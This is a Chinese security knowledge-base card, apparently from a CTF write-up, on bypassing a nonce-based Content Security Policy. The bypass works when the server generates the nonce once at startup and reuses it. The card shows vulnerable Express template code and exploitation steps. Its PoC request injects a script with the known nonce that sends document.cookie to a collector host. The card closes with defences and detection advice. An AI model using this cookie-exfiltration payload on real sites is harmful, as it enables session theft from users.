---
id: web-generic-xss-csp-static-nonce-reuse-injected-script
title: CSP nonce 静态复用绕过：服务启动时只生成一次的 nonce 可被预先读取，注入带同一 nonce 的内联 script 即可在 script-src nonce-xxx 策略下执行任意 JS
type: scenario
domain: web
path: web/generic/xss
technique: csp-static-nonce-reuse-injected-script
tags:
- xss
- csp
- nonce
- csp-bypass
- static-nonce
- ctf
- reflected-xss
- cookie-theft
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V936
  verified_at: '2026-11-17T23:55:19+08:00'
  notes: 已对照原文与图片核对：源码中 NONCE=crypto.randomBytes(16) 为模块级常量、CSP 头 script-src 'nonce-' 与模板 H1 反射 name 一致；原文 payload 带同一 nonce 外带 document.cookie，图 10 hookb.in 收到 secret cookie 实证。此卡为服务端 nonce 生成时机错误，与 base-uri/不完整标签等解析层绕过不同链。无版本信息，未复跑。
url: /docs/web/generic/xss/web-generic-xss-csp-static-nonce-reuse-injected-script/
draft: false
kb_aliases:
- CSP nonce 固定复用
- 静态 nonce 绕过
- nonce 可预测
- BabierCSP
- nonce-based CSP bypass
- script-src nonce 绕过
---

## 一句话结论

当应用的 CSP 使用 `script-src 'nonce-xxx'`，但 nonce 是在服务启动时用 `crypto.randomBytes(...)` 生成一次的全局常量（而非每个响应随机生成）时，攻击者先正常请求一次页面就能读到这个固定 nonce，再把自己的 `<script nonce=已知值>...</script>` 注入反射点，浏览器按 nonce 放行，任意 JS 在目标源下执行——CSP 完全失效，可进一步外带 document.cookie 等数据。

## 原理

- **CSP nonce 的安全前提是“每响应随机且不可预测”**：`script-src 'nonce-<随机值>'` 只允许带匹配 nonce 的内联脚本执行，其防护力来自攻击者无法在构造 payload 时知道本次响应会使用的 nonce。规范要求 nonce 每次响应都重新生成、足够随机。
- **漏洞写法**：示例应用在请求处理函数之外执行 `const NONCE = crypto.randomBytes(16).toString('base64')`，进程启动后 NONCE 固定不变；每次响应都把同一个 `nonce-${NONCE}` 写进 CSP 头，页面里的合法 `<script nonce=${NONCE}>` 也引用它。
- **为什么可绕过**：nonce 不再保密——攻击者可以先请求任意一次页面（或读同一页面源码中合法 script 标签的 nonce 属性）拿到该常量，再用它构造注入脚本。由于服务端对 `name` 等参数的反射没有 HTML 转义，`<h1>${name}</h1>` 处的注入点可插入 `<script nonce=固定值>`，浏览器只核对 nonce 值是否匹配，不关心脚本来自合法模板还是攻击者注入。
- **与其它 nonce 绕过的区别**：base-uri 劫持、不完整 script 标签复用属性等技巧利用浏览器解析特性；本场景不依赖浏览器怪癖，纯粹是服务端 nonce 生成时机错误（一次性常量），任何版本浏览器都会放行。
- **危害**：脚本在目标页面的源下执行，可读取非 HttpOnly 的 document.cookie、发起同源请求、读取页面内敏感数据，并可把结果拼到 location 或 fetch 到攻击者收集端；若管理员机器人访问，则等价于盗取管理员会话。

## 触发条件

- CSP 采用 nonce 机制（`script-src 'nonce-...'`，通常还有 `default-src` 限制），且 nonce 是硬编码值或进程启动时生成一次的常量，跨请求、跨用户不变。
- 页面存在 HTML 注入点（反射型参数、存储型内容等），且注入内容未被 HTML 转义；注入点所在文档的响应带有该 CSP 头。
- 攻击者能提前获取 nonce：直接请求目标页面读取合法 script 标签的 nonce，或从响应头/源码中拿到。
- 目标站存在值得窃取的数据（cookie 非 HttpOnly、页面 token 等），非必需但决定危害大小。

## 利用步骤

1. 正常访问目标页面，查看 `Content-Security-Policy` 响应头与页面源码，确认 `script-src 'nonce-<值>'`，记录 nonce 字符串。
2. 刷新/多次请求对比 nonce 是否变化；若始终相同，确认是静态 nonce。
3. 在注入点构造内联脚本并带上该 nonce，例如 `?name=<script nonce=已知值>document.location='https://collector/?c='+document.cookie</script>`（URL 编码后发送）。
4. 让受害者（如管理员机器人）访问该 URL，或直接自己验证弹窗/外带请求。
5. 在收集端查看请求，确认 document.cookie 等数据被带回；必要时扩展为 fetch 同源页面、读取 CSRF token 等。

## PoC

存在漏洞的模板结构（nonce 在模块加载时生成一次，全进程复用）：

```js
const NONCE = crypto.randomBytes(16).toString('base64');   // 全局常量，每请求不变

const template = name => `
<html>
${name === '' ? '' : `<h1>${name}</h1>`}
<script nonce=${NONCE}>/* 合法脚本 */</script>
</html>`;

app.get('/', (req, res) => {
  res.setHeader('Content-Security-Policy', `default-src none; script-src 'nonce-${NONCE}';`);
  res.send(template(req.query.name || ''));
});
```

利用请求（先读取页面得到 nonce，再注入带 nonce 的内联脚本）：

```http
GET /?name=%3Cscript%20nonce%3D%3C已读取的nonce%3E%3Edocument.location%3D%27https%3A%2F%2Fcollector%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E HTTP/1.1
Host: target
```

浏览器把注入的 `<script nonce=...>` 视为合法内联脚本执行，外带请求出现在收集端（原文演示为 hookb.in 收到包含 secret cookie 的查询串）。

## 变体与关联

- 变体：nonce 硬编码在配置/模板中、由固定种子派生、或只在部署时生成一次；多实例部署时同一 nonce 被所有用户共享。
- 变体：与存储型 XSS 结合时，攻击者可先匿名访问一次读取 nonce，再提交带 nonce 的存储 payload，等待管理员查看。
- 关联：[[web-generic-xss-csp-nonce-base-uri-relative-script]]（base 标签劫持相对脚本的 nonce 复用）、[[web-generic-xss-csp-nonce-incomplete-script-duplicate-attr]]（解析器层面窃取 nonce）、[[web-generic-xss-csp-self-jsonp-callback-bypass]]（无 nonce 时借同源 JSONP）、[[web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback]]（白名单域回调绕过）。
- 环境差异：若 CSP 同时包含 `strict-dynamic`，注入的非 parser-inserted 脚本可能受限，需结合具体策略判断。

## 检测与防御

- 防御：nonce 必须每个响应重新生成（至少 128 位密码学随机），绝不复用；模板只从本次响应变量取 nonce；对反射参数做 HTML 转义；启用 `strict-dynamic` 并配合 hash 减少可注入面；cookie 加 HttpOnly/SameSite；用 CSP report 监控违规。
- 检测：多次请求比较 CSP nonce 是否相同；代码审计中搜索模块级/全局 `nonce` 常量与 `randomBytes` 的生成位置；WAF 侧检测带 `nonce=` 属性的注入载荷与异常外带请求。
- 注意：验证时使用自己的测试应用或 CTF 靶场，不要在未授权站点测试数据外带。
